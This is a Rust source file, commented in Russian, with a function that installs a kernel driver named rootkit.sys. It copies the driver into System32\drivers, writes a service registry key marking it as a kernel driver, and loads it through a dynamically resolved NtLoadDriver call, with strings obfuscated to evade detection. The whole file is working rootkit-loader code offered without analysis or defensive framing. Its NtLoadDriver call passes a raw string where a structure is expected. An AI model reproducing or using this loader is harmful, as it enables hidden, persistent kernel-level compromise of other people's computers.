
use windows::Win32::System::Registry::*;
use windows::Win32::System::LibraryLoader::{GetModuleHandleA, GetProcAddress};
use windows::core::PCSTR;
use obfstr::obfstr;
use std::ffi::OsStr;
use std::os::windows::ffi::OsStrExt;

pub unsafe fn load_driver() {
    let sys_src = "C:\\Windows\\System32\\drivers\\rootkit.sys";
    
    // 1. Копируем драйвер в системную папку
    if let Ok(current_exe) = std::env::current_exe() {
        let payload_path = current_exe.parent().unwrap().join("rootkit.sys");
        if payload_path.exists() {
            let _ = std::fs::copy(&payload_path, sys_src);
        }
    }

    // 2. Прописываем драйвер в реестр
    let subkey = obfstr!("SYSTEM\\CurrentControlSet\\Services\\rootkit");
    let subkey_wide: Vec<u16> = OsStr::new(subkey).encode_wide().chain(std::iter::once(0)).collect();
    
    let mut hkey = HKEY::default();
    if RegCreateKeyW(HKEY_LOCAL_MACHINE, windows::core::PCWSTR(subkey_wide.as_ptr()), &mut hkey).is_ok() {
        let img_path = obfstr!("\\??\\C:\\Windows\\System32\\drivers\\rootkit.sys");
        let img_path_wide: Vec<u16> = OsStr::new(img_path).encode_wide().chain(std::iter::once(0)).collect();
        
        let _ = RegSetValueExW(hkey, windows::core::PCWSTR(obfstr!("ImagePath").encode_utf16().chain(std::iter::once(0)).collect::<Vec<u16>>().as_ptr()), 0, REG_SZ, Some(std::slice::from_raw_parts(img_path_wide.as_ptr() as *const u8, img_path_wide.len() * 2)));
        
        let type_data: u32 = 1; // SERVICE_KERNEL_DRIVER
        let _ = RegSetValueExW(hkey, windows::core::PCWSTR(obfstr!("Type").encode_utf16().chain(std::iter::once(0)).collect::<Vec<u16>>().as_ptr()), 0, REG_DWORD, Some(std::slice::from_raw_parts(&type_data as *const u32 as *const u8, 4)));
        
        let _ = RegCloseKey(hkey);
    }

    // 3. Вызываем NtLoadDriver
    if let Ok(ntdll) = GetModuleHandleA(PCSTR(obfstr!("ntdll.dll").as_ptr())) {
        if let Some(addr) = GetProcAddress(ntdll, PCSTR(obfstr!("NtLoadDriver").as_ptr())) {
            let nt_load_driver: unsafe extern "system" fn(*const u16) -> i32 = std::mem::transmute(addr);
            
            // Формируем путь в формате NT для NtLoadDriver
            let reg_path = obfstr!("\\Registry\\Machine\\System\\CurrentControlSet\\Services\\rootkit");
            let reg_path_wide: Vec<u16> = OsStr::new(reg_path).encode_wide().chain(std::iter::once(0)).collect();
            
            // Вызов (Упрощенная передача UNICODE_STRING)
            let _ = nt_load_driver(reg_path_wide.as_ptr());
        }
    }
}
